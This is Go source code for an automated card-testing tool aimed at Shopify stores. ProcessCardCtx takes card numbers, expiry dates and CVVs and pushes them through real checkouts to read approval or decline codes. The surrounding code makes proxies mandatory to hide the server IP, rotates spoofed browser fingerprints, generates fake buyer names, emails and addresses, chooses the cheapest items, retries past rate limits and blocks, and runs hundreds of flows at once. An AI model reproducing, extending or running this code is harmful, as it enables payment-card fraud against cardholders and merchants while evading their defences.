					pet, _ := pe["__typename"].(string)
					if pet == "PaymentFailed" {
						pc, _ := pe["code"].(string)
						pm, _ := pe["messageUntranslated"].(string)
						if (pc == "GENERIC_ERROR" || pc == "PAYMENT_FAILED" || pc == "") && pm != "" {
							return true, pm
						}
						if pc != "" {
							return true, pc
						}
						return true, "PAYMENT_FAILED"
					}
					code, _ := pe["code"].(string)
					if code == "" {
						code = pet
					}
					if code == "" {
						code = "UNKNOWN_ERROR"
					}
					return true, code
				} else if ptn == "ActionRequiredReceipt" {
					return true, "OTP_REQUIRED"
				}
				if ptn != "ProcessingReceipt" && ptn != "WaitingReceipt" {
					return false, ""
				}
				continue
			}
		}
		if !strings.Contains(finalText, "WaitingReceipt") {
			return false, ""
		}
	}
	return false, ""
}

// createVaultClient dials the PCI vault with certificate verification ON.
// The general client skips verification for store traffic behind TLS
// intercepting proxies — the vault carries the full PAN and must stay pinned.
func createVaultClient(proxyURL string) *http.Client {
	transport := &http.Transport{
		DialContext:         (&net.Dialer{Timeout: 10 * time.Second, KeepAlive: 30 * time.Second}).DialContext,
		MaxIdleConns:        100,
		MaxIdleConnsPerHost: 10,
		IdleConnTimeout:     90 * time.Second,
	}
	if proxyURL != "" {
		if pURL, err := url.Parse(proxyURL); err == nil {
			transport.Proxy = http.ProxyURL(pURL)
		}
	}
	return &http.Client{Transport: transport, Timeout: 16 * time.Second}
}

// apiAuth guards mutating endpoints; active only when API_TOKEN env is set.
// A public URL without a lock means anyone holding it runs your proxies dry.
func apiAuth(next http.HandlerFunc) http.HandlerFunc {
	token := os.Getenv("API_TOKEN")
	return func(w http.ResponseWriter, r *http.Request) {
		if token != "" && r.Header.Get("X-Api-Token") != token {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusUnauthorized)
			w.Write([]byte(`{"error":"unauthorized"}`))
			return
		}
		next(w, r)
	}
}

// retriableFailure classifies flow errors worth retrying. Terminal verdicts
// (declines/approvals) and dead-simple site facts (login wall, non-shopify)
// never retry — only transport/edge noise burns another attempt.
func retriableFailure(msg string) bool {
	for _, s := range []string{
		"proxyconnect", "tls:", "timeout", "connection refused", "reset by peer",
		"no such host", "Bad Gateway", "Gateway Timeout", "Rate limited",
		"Throttled", "HTML block page", "Failed to get session token",
		"Empty response", "Attempt token not found", "Poll timeout",
		"Cart failed with status", "Request failed", "NETWORK_ERROR",
		"Change Proxy or Site", "ORDER_TOTAL_CHANGED",
	} {
		if strings.Contains(msg, s) {
			return true
		}
	}
	return false
}

// checkWithRetries wraps ProcessCardCtx with bounded retries on transient
// failures. ok-verdicts (approvals AND declines) never retry.
func checkWithRetries(ctx context.Context, cc, mes, ano, cvv, site, variantID, proxy string, triedDigital bool, maxPrice float64) (bool, string, string, string, string) {
	const maxAttempts = 3
	backoffs := []time.Duration{2 * time.Second, 5 * time.Second}
	var ok bool
	var msg, gw, tp, curr string
	for attempt := 1; attempt <= maxAttempts; attempt++ {
		if ctx.Err() != nil {
			break
		}
		ok, msg, gw, tp, curr = ProcessCardCtx(ctx, cc, mes, ano, cvv, site, variantID, proxy, triedDigital, maxPrice)
		if ok || !retriableFailure(msg) || attempt == maxAttempts {
			if !ok && attempt > 1 {
				msg = fmt.Sprintf("%s (after %d tries)", msg, attempt)
			}
			return ok, msg, gw, tp, curr
		}
		select {
		case <-ctx.Done():
			return ok, msg, gw, tp, curr
		case <-time.After(backoffs[attempt-1]):
		}
	}
	return ok, msg, gw, tp, curr
}

// workerCap sizes the concurrency semaphore from VPS specs:
//   - per check ~1 live goroutine doing ~10 short HTTP calls: CPU-light,
//     blocked on network almost all the time (~1-2MB heap at peak)
//   - 50 in-flight flows per core stays trivial on CPU; RAM is the real
//     limit, so the mem-guard scales down further on small VMs
//
// workers = max(cores * 50, 50), then 24 workers per free GB (small VMs),
// MAX_WORKERS env overrides the computed value in either direction.
func workerCap() int {
	cores := runtime.NumCPU()
	workers := cores * 50
	if workers < 50 {
		workers = 50
	}
	if mem := freeMemMB(); mem > 0 {
		if cap2 := int(mem / 1024 * 24); cap2 < workers {
			workers = cap2
			if workers < 25 {
				workers = 25
			}
		}
	}
	if v := os.Getenv("MAX_WORKERS"); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			workers = n
		}
	}
	// fd sanity: each flow holds ~10 fds; keep well under the soft limit
	if nofile := nofileSoft(); nofile > 0 {
		if cap2 := int(nofile-1000) / 10; cap2 > 25 && cap2 < workers {
			workers = cap2
		}
	}
	return workers
}

// nofileSoft reads the current RLIMIT_NOFILE soft limit (0 when unknown).
func nofileSoft() int64 {
	var lim syscall.Rlimit
	if err := syscall.Getrlimit(syscall.RLIMIT_NOFILE, &lim); err != nil {
		return 0
	}
	return int64(lim.Cur)
}

func freeMemMB() int64 {
	raw, err := os.ReadFile("/proc/meminfo")
	if err != nil {
		return 0
	}
	for _, line := range strings.Split(string(raw), "\n") {
		if strings.HasPrefix(line, "MemAvailable:") {
			var kb int64
			fmt.Sscanf(line, "MemAvailable: %d", &kb)
			return kb / 1024
		}
	}
	return 0
}

// checkSem caps concurrent checkout flows; each flow fans out to ~10 upstream
// requests and previously ran fully unbounded.
var checkSem = make(chan struct{}, workerCap())

// codeMap consolidates the gateway error-code translations that were
// duplicated at every SubmitRejected site.
var codeMap = map[string]string{
	"DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE": "No delivery available (site ships locally only)",
	"DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE":                      "No delivery available (site ships locally only)",
	"REQUIRED_ARTIFACTS_UNAVAILABLE":                               "Checkout requirements not met",
}

var cleanRespPatterns = []*regexp.Regexp{
	regexp.MustCompile(`(?i)(PAYMENTS_[A-Z_]+)`),
	regexp.MustCompile(`(?i)(CARD_[A-Z_]+)`),
	regexp.MustCompile(`(?i)([A-Z]+_[A-Z]+_[A-Z_]+)`),
	regexp.MustCompile(`(?i)([A-Z]+_[A-Z_]+)`),
	regexp.MustCompile(`(?i)code["']?\s*[:=]\s*["']?([^"',]+)["']?`),
	regexp.MustCompile(`(?i)\{"code":"([^"]+)"`),
	regexp.MustCompile(`(?i)'code':'([^']+)'`),
}

type UAProfile struct {
	UserAgent       string
	SecChUa         string
	SecChUaMobile   string
	SecChUaPlatform string
}

var uaProfiles = []UAProfile{
	{
		UserAgent:       "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
		SecChUa:         `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`,
		SecChUaMobile:   "?0",
		SecChUaPlatform: `"macOS"`,
	},
	{
		UserAgent:       "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
		SecChUa:         `"Chromium";v="146", "Google Chrome";v="146", "Not-A.Brand";v="24"`,
		SecChUaMobile:   "?0",
		SecChUaPlatform: `"macOS"`,
	},
	{
		UserAgent:       "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edg/146.0.0.0",
		SecChUa:         `"Chromium";v="146", "Not-A.Brand";v="24", "Microsoft Edge";v="146"`,
		SecChUaMobile:   "?0",
		SecChUaPlatform: `"macOS"`,
	},
	{
		UserAgent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
	},
	{
		UserAgent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Safari/605.1.15",
	},
	{
		UserAgent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15",
	},
	{
		UserAgent: "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
	},
	{
		UserAgent: "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1",
	},
	{
		UserAgent: "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_8 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6.1 Mobile/15E148 Safari/604.1",
	},
	{
		UserAgent: "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/124.0.6367.88 Mobile/15E148 Safari/604.1",
	},
	{
		UserAgent: "Mozilla/5.0 (iPad; CPU OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
	},
	{
		UserAgent:       "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
		SecChUa:         `"Chromium";v="146", "Google Chrome";v="146", "Not-A.Brand";v="24"`,
		SecChUaMobile:   "?0",
		SecChUaPlatform: `"Windows"`,
	},
	{
		UserAgent:       "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edg/146.0.0.0",
		SecChUa:         `"Chromium";v="146", "Not-A.Brand";v="24", "Microsoft Edge";v="146"`,
		SecChUaMobile:   "?0",
		SecChUaPlatform: `"Windows"`,
	},
	{
		UserAgent:       "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
		SecChUa:         `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`,
		SecChUaMobile:   "?0",
		SecChUaPlatform: `"Windows"`,
	},
}

func pickUAProfile() UAProfile {
	return uaProfiles[rand.Intn(len(uaProfiles))]
}

// pickAddr picks a plausible address by store TLD, falling back to DEFAULT.
// The old cc/rc parameters were dead — callers always passed empty strings.
func pickAddr(rawURL string) Address {
	dom := ""
	if u, err := url.Parse(rawURL); err == nil {
		dom = u.Hostname()
	}
	parts := strings.Split(dom, ".")
	if len(parts) == 0 {
		return Address{}
	}
	tcn := strings.ToUpper(parts[len(parts)-1])
	if entries, ok := book[tcn]; ok && len(entries) > 0 {
		return entries[rand.Intn(len(entries))]
	}
	if entries, ok := book["DEFAULT"]; ok && len(entries) > 0 {
		return entries[rand.Intn(len(entries))]
	}
	return Address{}
}

func extractBetween(text, start, end string) string {
	if text == "" || start == "" || end == "" {
		return ""
	}
	parts := strings.SplitN(text, start, 2)
	if len(parts) > 1 {
		subParts := strings.SplitN(parts[1], end, 2)
		if len(subParts) > 1 {
			return subParts[0]
		}
	}
	return ""
}

var firstNames = []string{
	"James", "John", "Robert", "Michael", "William", "David", "Richard",
	"Joseph", "Thomas", "Charles", "Christopher", "Daniel", "Matthew",
	"Anthony", "Mark", "Donald", "Steven", "Paul", "Andrew", "Kenneth",
	"Joshua", "Kevin", "Brian", "George", "Timothy", "Ronald", "Edward",
	"Jason", "Jeffrey", "Ryan", "Jacob", "Gary", "Nicholas", "Eric",
	"Jonathan", "Stephen", "Larry", "Justin", "Scott", "Brandon",
	"Mary", "Patricia", "Jennifer", "Linda", "Barbara", "Susan", "Jessica",
	"Sarah", "Karen", "Lisa", "Nancy", "Betty", "Margaret", "Sandra",
	"Ashley", "Dorothy", "Kimberly", "Emily", "Donna", "Michelle", "Carol",
	"Amanda", "Melissa", "Deborah", "Stephanie", "Rebecca", "Sharon",
	"Laura", "Cynthia", "Kathleen", "Amy", "Angela", "Shirley", "Anna",
	"Brenda", "Pamela", "Emma", "Nicole", "Helen", "Samantha", "Katherine",
	"Christine", "Debra", "Rachel", "Carolyn", "Janet", "Catherine", "Maria",
}

var lastNames = []string{
	"Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
	"Davis", "Rodriguez", "Martinez", "Hernandez", "Lopez", "Gonzalez",
	"Wilson", "Anderson", "Thomas", "Taylor", "Moore", "Jackson", "Martin",
	"Lee", "Perez", "Thompson", "White", "Harris", "Sanchez", "Clark",
	"Ramirez", "Lewis", "Robinson", "Walker", "Young", "Allen", "King",
	"Wright", "Scott", "Torres", "Nguyen", "Hill", "Flores", "Green",
	"Adams", "Nelson", "Baker", "Hall", "Rivera", "Campbell", "Mitchell",
	"Carter", "Roberts", "Turner", "Phillips", "Evans", "Collins", "Stewart",
	"Morris", "Murphy", "Cook", "Rogers", "Gutierrez", "Ortiz", "Morgan",
	"Cooper", "Peterson", "Bailey", "Reed", "Kelly", "Howard", "Ramos",
	"Kim", "Cox", "Ward", "Richardson", "Watson", "Brooks", "Chavez",
	"Wood", "James", "Bennett", "Gray", "Mendoza", "Ruiz", "Hughes",
	"Price", "Butler", "Foster", "Bryant", "Alexander", "Russell", "Griffin",
	"Diaz", "Hayes", "Myers", "Ford", "Hamilton", "Graham", "Sullivan",
}

func getRandomName() (string, string) {
	return firstNames[rand.Intn(len(firstNames))], lastNames[rand.Intn(len(lastNames))]
}

func generateEmail(first, last string) string {
	domains := []string{
		"gmail.com", "yahoo.com", "outlook.com", "hotmail.com",
		"icloud.com", "me.com", "mac.com",
		"protonmail.com", "pm.me",
		"aol.com", "live.com", "msn.com",
	}
	fLower := strings.ToLower(first)
	lLower := strings.ToLower(last)
	n := rand.Intn(999) + 1
	n2 := rand.Intn(90) + 10
	fInitial := ""
	if len(fLower) > 0 {
		fInitial = string(fLower[0])
	}
	variants := []string{
		fmt.Sprintf("%s.%s", fLower, lLower),
		fmt.Sprintf("%s%s", fLower, lLower),
		fmt.Sprintf("%s%s%d", fLower, lLower, n),
		fmt.Sprintf("%s%d.%s", fLower, n2, lLower),
		fmt.Sprintf("%s%s", fInitial, lLower),
		fmt.Sprintf("%s%s%d", fInitial, lLower, n),
		fmt.Sprintf("%s_%s", fLower, lLower),
		fmt.Sprintf("%s.%s", lLower, fLower),
	}
	domain := domains[rand.Intn(len(domains))]
	return fmt.Sprintf("%s@%s", variants[rand.Intn(len(variants))], domain)
}

// buildProxyURL normalises every accepted proxy notation into a URL. Schemes
// are honouring explicit prefixes; the auth form user:pass@host:port used to
// be forced onto http:// even for SOCKS (port heuristic below). Credentials
// are URL-escaped through url.UserPassword so special chars survive.
func buildProxyURL(proxyStr string) string {
	s := strings.TrimSpace(proxyStr)
	if s == "" {
		return ""
	}
	lower := strings.ToLower(s)
	for _, scheme := range []string{"http://", "https://", "socks4://", "socks4a://", "socks5://", "socks5h://"} {
		if strings.HasPrefix(lower, scheme) {
			return s
		}
	}
	if idx := strings.Index(s, "@"); idx > 0 {
		userinfo, hostport := s[:idx], s[idx+1:]
		u := &url.URL{Scheme: proxySchemeForPort(hostport), Host: hostport}
		if pair := strings.SplitN(userinfo, ":", 2); len(pair) == 2 {
			u.User = url.UserPassword(pair[0], pair[1])
		} else {
			u.User = url.User(userinfo)
		}
		return u.String()
	}
	parts := strings.SplitN(s, ":", 4)
	switch len(parts) {
	case 2: // host:port
		u := &url.URL{Scheme: proxySchemeForPort(parts[1]), Host: parts[0] + ":" + parts[1]}
		return u.String()
	case 4: // host:port:user:pass
		u := &url.URL{Scheme: proxySchemeForPort(parts[1]), Host: parts[0] + ":" + parts[1], User: url.UserPassword(parts[2], parts[3])}
		return u.String()
	}
	return ""
}

// proxySchemeForPort infers the scheme from well-known proxy ports.
func proxySchemeForPort(hostport string) string {
	if i := strings.LastIndex(hostport, ":"); i >= 0 {
		port := strings.TrimSpace(hostport[i+1:])
		switch port {
		case "1080", "1081", "1085", "9050", "9051", "9150":
			return "socks5"
		}
	}
	return "http"
}

func isCaptchaRequired(responseText string) bool {
	if responseText == "" {
		return false
	}
	indicators := []string{
		"CAPTCHA_REQUIRED",
		`"code":"CAPTCHA_REQUIRED"`,
		`'code':'CAPTCHA_REQUIRED'`,
		`"message":"CAPTCHA_REQUIRED"`,
		"captcha required",
		"CAPTCHA CHALLENGE",
		"hcaptcha",
		"h-captcha",
	}
	upper := strings.ToUpper(responseText)
	for _, ind := range indicators {
		if strings.Contains(upper, strings.ToUpper(ind)) {
			return true
		}
	}
	return false
}

// extractCleanResponse maps raw gateway text to a stable error code.
// Patterns are precompiled once instead of per call.
func extractCleanResponse(message string) string {
	if message == "" {
		return "UNKNOWN_ERROR"
	}
	for _, re := range cleanRespPatterns {
		matches := re.FindAllStringSubmatch(message, -1)
		for _, m := range matches {
			match := m[0]
			if len(m) > 1 {
				match = m[1]
			}
			match = strings.Trim(match, "{}:'\" ")
			if match != "" && strings.Contains(match, "_") && len(match) < 50 {
				return match
			}
		}
	}
	words := strings.Fields(message)
	if len(words) > 0 {
		firstWord := words[0]
		if strings.Contains(firstWord, "_") && firstWord == strings.ToUpper(firstWord) {
			return firstWord
		}
	}
	if len(message) > 50 {
		return message[:50]
	}
	return message
}

// ProductVariant maps variant objects from products.json.
type ProductVariant struct {
	ID                  interface{} `json:"id"`
	Price               interface{} `json:"price"`
	Available           *bool       `json:"available"`
	RequiresSellingPlan bool        `json:"requires_selling_plan"`
	RequiresShipping    *bool       `json:"requires_shipping"`
}

// Product maps product objects from products.json.
type Product struct {
	ID          interface{}      `json:"id"`
	Title       string           `json:"title"`
	Handle      string           `json:"handle"`
	ProductType string           `json:"product_type"`
	Variants    []ProductVariant `json:"variants"`
}

// ProductsResponse maps products.json response.
type ProductsResponse struct {
	Products []Product `json:"products"`
}

// ProductInfo holds metadata about selected checkout product.
type ProductInfo struct {
	Site             string
	Price            string
	VariantID        string
	Link             string
	RequiresShipping bool
	Variants         []string // cheapest-first candidates for cart retries
}

func createHTTPClient(proxyURL string, timeout time.Duration) *http.Client {
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
		},
		DialContext: (&net.Dialer{
			Timeout:   10 * time.Second,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		MaxIdleConns:        500,
		MaxIdleConnsPerHost: 100,
		IdleConnTimeout:     90 * time.Second,
	}
	if proxyURL != "" {
		if pURL, err := url.Parse(proxyURL); err == nil {
			transport.Proxy = http.ProxyURL(pURL)
		}
	}
	return &http.Client{
		Transport: transport,
		Timeout:   timeout,
	}
}

func syncFetchProducts(domain, proxyURL string, timeout time.Duration) ([]Product, error) {
	client := createHTTPClient(proxyURL, timeout)
	reqURL := fmt.Sprintf("%s/products.json?limit=250", domain)
	ua := pickUAProfile().UserAgent
	req, err := http.NewRequest("GET", reqURL, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", ua)
	req.Header.Set("Accept", "application/json, text/plain, */*")

	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	if resp.StatusCode == 401 {
		return nil, fmt.Errorf("Site requires login (401)")
	}
	if resp.StatusCode == 402 {
		return nil, fmt.Errorf("Site requires payment/password (402)")
	}
	if resp.StatusCode == 403 {
		return nil, fmt.Errorf("Access denied (403)")
	}
	if resp.StatusCode != 200 {
		return nil, fmt.Errorf("Site error (HTTP %d)", resp.StatusCode)
	}

	bodyBytes, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}
	text := string(bodyBytes)
	if !strings.Contains(strings.ToLower(text), "shopify") {
		return nil, fmt.Errorf("Not a Shopify site")
	}

	var pResp ProductsResponse
	if err := json.Unmarshal(bodyBytes, &pResp); err != nil {
		return nil, fmt.Errorf("Invalid JSON from site")
	}
	if len(pResp.Products) == 0 {
		return nil, fmt.Errorf("No products found")
	}

	result := pResp.Products
	page := 2
	for len(result)%250 == 0 && page <= 10 {
		pageURL := fmt.Sprintf("%s/products.json?limit=250&page=%d", domain, page)
		pReq, err := http.NewRequest("GET", pageURL, nil)
		if err != nil {
			break
		}
		pReq.Header.Set("User-Agent", ua)
		pRespHTTP, err := client.Do(pReq)
		if err != nil {
			break
		}
		if pRespHTTP.StatusCode != 200 {
			pRespHTTP.Body.Close()
			break
		}
		pBytes, err := io.ReadAll(pRespHTTP.Body)
		pRespHTTP.Body.Close()
		if err != nil {
			break
		}
		var nextResp ProductsResponse
		if err := json.Unmarshal(pBytes, &nextResp); err != nil || len(nextResp.Products) == 0 {
			break
		}
		result = append(result, nextResp.Products...)
		if len(nextResp.Products) < 250 {
			break
		}
		page++
	}

	return result, nil
}

func fetchProducts(domain, proxyStr string, physicalOnly bool) (ProductInfo, error) {
	if !strings.HasPrefix(domain, "http") {
		domain = "https://" + domain
	}
	proxyURL := buildProxyURL(proxyStr)

	products, err := func() ([]Product, error) {
		if proxyURL == "" {
			return nil, fmt.Errorf("proxy required — checkout must not run from the server IP")
		}
		return syncFetchProducts(domain, proxyURL, 17*time.Second)
	}()
	if err != nil {
		return ProductInfo{}, fmt.Errorf("Site error: %s", err.Error())
	}

	skipTypes := map[string]bool{
		"gift card": true, "gift cards": true, "gift_card": true, "gift_cards": true,
		"e-gift card": true, "egift card": true, "donation": true, "e-gift": true, "egift": true,
	}
	skipHandles := []string{"gift-card", "giftcard", "gift_card", "e-gift", "egift", "donation"}

	isUncheckable := func(p Product) bool {
		ptype := strings.TrimSpace(strings.ToLower(p.ProductType))
		handle := strings.ToLower(p.Handle)
		if skipTypes[ptype] {
			return true
		}
		for _, k := range skipHandles {
			if strings.Contains(handle, k) {
				return true
			}
		}
		return false
	}

	scanProducts := func(items []Product, skipUnavailable bool, physOnly bool) *ProductInfo {
		type variantCand struct {
			id     string
			price  float64
			ships  bool
			handle string
		}
		var cands []variantCand
		for _, product := range items {
			if len(product.Variants) == 0 || isUncheckable(product) {
				continue
			}
			for _, variant := range product.Variants {
				if skipUnavailable && variant.Available != nil && !*variant.Available {
					continue
				}
				if variant.RequiresSellingPlan {
					continue
				}

				priceFloat := 0.0
				switch v := variant.Price.(type) {
				case float64:
					priceFloat = v
				case string:
					clean := strings.ReplaceAll(v, ",", "")
					if pf, err := strconv.ParseFloat(clean, 64); err == nil {
						priceFloat = pf
					}
				}
				if priceFloat <= 0 {
					continue
				}

				ships := true
				if variant.RequiresShipping != nil && !*variant.RequiresShipping {
					ships = false
				}
				if physOnly && !ships {
					continue
				}

				cands = append(cands, variantCand{
					id:     variantIDString(variant.ID),
					price:  priceFloat,
					ships:  ships,
					handle: product.Handle,
				})
			}
		}
		if len(cands) == 0 {
			return nil
		}
		sort.Slice(cands, func(i, j int) bool {
			if cands[i].price != cands[j].price {
				return cands[i].price < cands[j].price
			}
			return !cands[i].ships && cands[j].ships
		})
		top := cands
		if len(top) > 25 {
			top = top[:25]
		}
		ids := make([]string, 0, len(top))
		for _, c := range top {
			ids = append(ids, c.id)
		}
		return &ProductInfo{
			Site:             domain,
			Price:            fmt.Sprintf("%.2f", cands[0].price),
			VariantID:        cands[0].id,
			Link:             fmt.Sprintf("%s/products/%s", domain, cands[0].handle),
			RequiresShipping: cands[0].ships,
			Variants:         ids,
		}
	}

	minProd := scanProducts(products, true, physicalOnly)
	if minProd == nil {
		minProd = scanProducts(products, false, physicalOnly)
	}

	if minProd != nil && minProd.VariantID != "" {
		return *minProd, nil
	}
	return ProductInfo{}, fmt.Errorf("No valid products with price > 0")
}

func makeGraphQLRequest(
	ctx context.Context,
	client *http.Client,
	cookies *[]*http.Cookie,
	graphqlURL string,
	params map[string]string,
	headers map[string]string,
	jsonData interface{},
	maxRetries int,
) (bool, string, bool) {
	reqURL := graphqlURL
	if len(params) > 0 {
		q := url.Values{}
		for k, v := range params {
			q.Set(k, v)
		}
		reqURL += "?" + q.Encode()
	}

	bodyBytes, err := json.Marshal(jsonData)
	if err != nil {
		return false, err.Error(), false
	}

	for attempt := 0; attempt <= maxRetries; attempt++ {
		req, err := http.NewRequestWithContext(ctx, "POST", reqURL, bytes.NewReader(bodyBytes))
		if err != nil {
			if attempt == maxRetries {
				return false, err.Error(), false
			}
			time.Sleep(1 * time.Second)
			continue
		}

		for k, v := range headers {
			req.Header.Set(k, v)
		}
		if cookies != nil {
			for _, c := range *cookies {
				req.AddCookie(c)
			}
		}

		resp, err := client.Do(req)
		if err != nil {
			if attempt == maxRetries {
				return false, err.Error(), false
			}
			time.Sleep(1 * time.Second)
			continue
		}

		if cookies != nil && len(resp.Cookies()) > 0 {
			addCookies(cookies, resp.Cookies())
		}

		respBytes, err := io.ReadAll(resp.Body)
		resp.Body.Close()
		if err != nil {
			if attempt == maxRetries {
				return false, err.Error(), false
			}
			time.Sleep(1 * time.Second)
			continue
		}

		respText := string(respBytes)
		status := resp.StatusCode

		if status == 429 || status == 503 || status == 402 {
			if attempt < maxRetries {
				time.Sleep(1 * time.Second)
				continue
			}
			return true, fmt.Sprintf("HTTP %d: Rate limited or blocked by site", status), false
		}
		if status == 403 {
			return true, "HTTP 403: IP blocked by site", false
		}

		return true, respText, false
	}

	return false, "", false
}

// ProcessCardCtx executes the full Shopify checkout card testing flow synchronously.
func ProcessCardCtx(ctx context.Context, cc, mes, ano, cvv, siteURL string, variantID string, proxyStr string, triedDigital bool, maxPrice float64) (ok bool, message string, gateway string, totalPrice string, currency string) {
	gateway = "UNKNOWN"
	totalPrice = "0.00"
	currency = "USD"

	ourl := siteURL
	if !strings.HasPrefix(ourl, "http") {
		ourl = "https://" + ourl
	}
	proxy := buildProxyURL(proxyStr)
	var checkpointData interface{}
	runningTotal := "0.00"

	defer func() {
		if r := recover(); r != nil {
			ok = false
			message = fmt.Sprintf("PANIC: %v | %s", r, stackTail())
		}
	}()

	profile := pickUAProfile()
	acceptLangs := []string{
		"en-US,en;q=0.9",
		"en-GB,en;q=0.9,en-US;q=0.8",
		"en-US,en;q=0.8,en-GB;q=0.6",
	}
	acceptLang := acceptLangs[rand.Intn(len(acceptLangs))]

	headers := map[string]string{
		"User-Agent":      profile.UserAgent,
		"Accept":          "application/json, text/plain, */*",
		"Accept-Language": acceptLang,
		"Content-Type":    "application/json",
		"Origin":          ourl,
		"Referer":         ourl,
	}
	if profile.SecChUa != "" {
		headers["sec-ch-ua"] = profile.SecChUa
		headers["sec-ch-ua-mobile"] = profile.SecChUaMobile
		headers["sec-ch-ua-platform"] = profile.SecChUaPlatform
	}

	addressInfo := pickAddr(ourl)
	countryCode := addressInfo.CountryCode
	firstName, lastName := getRandomName()
	email := generateEmail(firstName, lastName)

	phone := addressInfo.Phone
	street := addressInfo.Address1
	city := addressInfo.City
	state := addressInfo.ZoneCode
	sZip := addressInfo.PostalCode
	address2 := ""

	requiresShipping := true
	var cartCandidates []string
	if variantID == "" {
		info, err := fetchProducts(ourl, proxyStr, false)
		if err != nil {
			return false, err.Error(), gateway, totalPrice, currency
		}
		variantID = info.VariantID
		requiresShipping = info.RequiresShipping
		cartCandidates = info.Variants
	}
	if len(cartCandidates) == 0 {
		cartCandidates = []string{variantID}
	}

	client := createHTTPClient(proxy, 16*time.Second)

	defer client.CloseIdleConnections()
	var cookies []*http.Cookie

	cartURL := ourl + "/cart/add.js"
	checkoutURLTarget := ourl + "/checkout/"

	cartHeaders := make(map[string]string)
	for k, v := range headers {
		cartHeaders[k] = v
	}
	cartHeaders["Content-Type"] = "application/x-www-form-urlencoded"
	cartHeaders["Accept"] = "application/json, text/javascript"

	var cartStatus int
	cartOK := false
	for _, cand := range cartCandidates {
		cartReq, err := http.NewRequestWithContext(ctx, "POST", cartURL, strings.NewReader(fmt.Sprintf("id=%s&quantity=1", cand)))
		cartStatus = 0
		cartOK = false
		if err == nil {
			for k, v := range cartHeaders {
				cartReq.Header.Set(k, v)
			}
			resp, err := client.Do(cartReq)
			if err == nil {
				cartStatus = resp.StatusCode
				cartOK = (cartStatus == 200)
				addCookies(&cookies, resp.Cookies())
				if os.Getenv("API_DEBUG") != "" && !cartOK {
					db, _ := io.ReadAll(resp.Body)
					resp.Body.Close()
					fmt.Printf("[debug-cart] form resp %d: %.300s\n", cartStatus, string(db))
				} else {
					resp.Body.Close()
				}
			}
		}
		if os.Getenv("API_DEBUG") != "" {
			fmt.Printf("[debug-cart] cand=%s status=%d\n", cand, cartStatus)
		}
		if cartOK {
			variantID = cand
			break
		}

		altHeaders := make(map[string]string)
		for k, v := range headers {
			altHeaders[k] = v
		}
		altHeaders["Content-Type"] = "application/json"
		altHeaders["Accept"] = "application/json"

		cartJSONData := map[string]interface{}{
			"items": []map[string]interface{}{
				{"id": variantItemID(cand), "quantity": 1},
			},
		}
		bodyBytes, _ := json.Marshal(cartJSONData)
		altReq, err := http.NewRequestWithContext(ctx, "POST", cartURL, bytes.NewReader(bodyBytes))
		if err == nil {
			for k, v := range altHeaders {
				altReq.Header.Set(k, v)
			}
			for _, c := range cookies {
				altReq.AddCookie(c)
			}
			resp, err := client.Do(altReq)
			if err == nil {
				cartStatus = resp.StatusCode
				cartOK = (cartStatus == 200)
				addCookies(&cookies, resp.Cookies())
				resp.Body.Close()
			}
		}
		if cartOK {
			variantID = cand
			break
		}
		time.Sleep(250 * time.Millisecond)
	}

	if !cartOK {
		return false, fmt.Sprintf("Cart failed with status %d (variants tried: %d)", cartStatus, len(cartCandidates)), gateway, totalPrice, currency
	}

	checkoutHeaders := make(map[string]string)
	for k, v := range headers {
		checkoutHeaders[k] = v
	}
	checkoutHeaders["Accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
	checkoutHeaders["sec-fetch-dest"] = "document"
	checkoutHeaders["sec-fetch-mode"] = "navigate"
	checkoutHeaders["sec-fetch-site"] = "same-origin"
	checkoutHeaders["sec-fetch-user"] = "?1"

